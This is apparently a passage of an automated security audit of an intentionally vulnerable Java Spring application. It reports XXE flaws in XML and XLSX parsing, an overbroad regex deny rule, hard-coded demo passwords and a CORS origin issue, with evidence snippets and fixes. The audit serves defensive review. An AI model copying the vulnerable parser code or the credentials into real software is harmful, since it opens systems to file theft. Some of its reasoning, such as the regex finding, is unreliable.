  The provided Java code contains multiple endpoints that parse XML input from HTTP requests without properly securing against XML External Entity (XXE) attacks. An attacker can exploit this by sending a crafted XML payload that:
  - **External Entity Injection**: Allows the inclusion of external entities, potentially leading to:
    - **Data Exposure**: Reading sensitive files from the server.
    - **Denial of Service (DoS)**: Causing the server to perform excessive processing or network requests.
    - **Server-Side Request Forgery (SSRF)**: Manipulating the server into making unauthorized requests.

  **Fix**:
  - **Disable External Entities**: For parsers, explicitly set features to disallow DOCTYPE declarations and external entities (e.g., `http://apache.org/xml/features/disallow-doctype-decl`, `http://xml.org/sax/features/external-general-entities`, and `http://xml.org/sax/features/external-parameter-entities` to `true` or `false` as appropriate).
  - **Upgrade Dependencies**: Ensure dom4j is upgraded to version 2.1.1 or higher for `DocumentHelper`.
  - **Validate and Sanitize Input**: Implement robust validation and sanitization for all input data, though this is more of a general security best practice.

### Additional Note:
- The `xmlbeam/vuln` endpoint, while mentioned, does not directly exhibit the traditional XXE vulnerability pattern shown in the evidence. Its security would depend on the implementation details of `XMLBeam` and the `UserPayload` interface, which are not fully elaborated here. Always ensure any library used for parsing input (JSON, XML, etc.) is configured to prevent injection attacks.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### HIGH XML External Entity (XXE) Injection
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java`:46
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: 
An attacker can exploit this vulnerability by uploading a specially crafted `.xlsx` file containing malicious XML External Entity (XXE) declarations. When the `XSSFWorkbook` constructor processes the file's input stream, it may parse and evaluate the embedded XXE, potentially leading to:
	* **Data Exposure**: Extraction of sensitive data from the server (e.g., files, environment variables).
	* **Denial of Service (DoS)**: Consumption of server resources, leading to unavailability.
	* **Server-Side Request Forgery (SSRF)**: Indirect network requests initiated by the server, potentially targeting internal services.

**Note**: As mentioned in the code comments, updating the Apache POI library to version 3.15 or above is recommended to fix this vulnerability, as versions 3.10 and below are susceptible to XXE, and versions 3.14 and below may also face DoS issues related to this.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java`:35, 41
- **CWE**: CWE-611
- **Evidence**:
```java
34      @PostMapping("/readxlsx")
35      public void xllx_streamer_xxe(MultipartFile file) throws IOException {
36          StreamingReader.builder().open(file.getInputStream());
...
40      public static void main(String[] args) throws Exception {
41          StreamingReader.builder().open((new FileInputStream("poc.xlsx")));
```
- **Explanation**: 
An attacker can exploit this vulnerability by uploading a specially crafted XLSX file containing malicious XML External Entity (XXE) declarations. When the `StreamingReader` processes the uploaded file (line 35) or a file loaded through the `main` method (line 41), it may parse and execute the embedded XXE, potentially leading to:
	* **Arbitrary File Reading**: Exfiltrating sensitive data from the server's filesystem.
	* **Denial of Service (DoS)**: Causing the application to consume excessive resources.
	* **Possible Remote Code Execution (RCE)**: In scenarios where the XXE can be leveraged to execute system commands, though this typically depends on additional vulnerabilities.

**Mitigation**: As hinted in the code comments, updating `xlsx-streamer` to version 2.1.0 or above is recommended, as this version likely includes fixes for known XXE vulnerabilities. Additionally, consider validating and sanitizing file uploads, and configure your XML parsers to disable external entity resolution.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### MEDIUM
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java`:79
- **CWE**: CWE-184 (Insecure Regex Pattern)
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: 
The regular expression `"/black_path.*"` used in `regexMatchers` is vulnerable to unintended pattern matching due to the `.*` at the end. This can lead to over-restriction or under-restriction of access, depending on the intended security policy. For instance, this pattern might inadvertently match and deny access to legitimate paths starting with `/black_path` but intended for authorized users (e.g., `/black_path/admin`). An attacker could exploit this by manipulating URLs to either gain unauthorized access to paths not intended to be restricted or by leveraging the denial to conduct availability attacks. To fix, use more specific regex patterns that accurately reflect the intended access control policy, or consider using `antMatchers` for simpler, more predictable matching.

---

### LOW
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java`:110-115
- **CWE**: CWE-259 (Use of Hard-coded Password)
- **Evidence**:
```java
@Autowired
public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
    auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
}
```
- **Explanation**: 
Hard-coded passwords are used for in-memory authentication. Although this might be for demonstration or testing purposes, in a production environment, this practice is insecure. An attacker with access to the codebase can obtain these credentials. To mitigate, consider using environment variables, secure secret storage (like HashiCorp's Vault), or dynamically generated credentials for testing environments.

---

### MEDIUM
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java`:101-105
- **CWE**: CWE-346 (Origin Validation Error)
- **Evidence**:
```java
configuration.setAllowedOrigins(allowOrigins);
...
allowOrigins.add("joychou.org"); // Note: No scheme specified
allowOrigins.add("https://test.joychou.me");
```
- **Explanation**: 
The CORS configuration allows origins without specifying the scheme (HTTP/HTTPS) for `joychou.org`, which could lead to vulnerabilities if a user's browser is tricked into making requests to the HTTP version of the site, potentially exposing sensitive data to eavesdropping or man-in-the-middle attacks. Specify the scheme explicitly for all allowed origins to ensure security.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
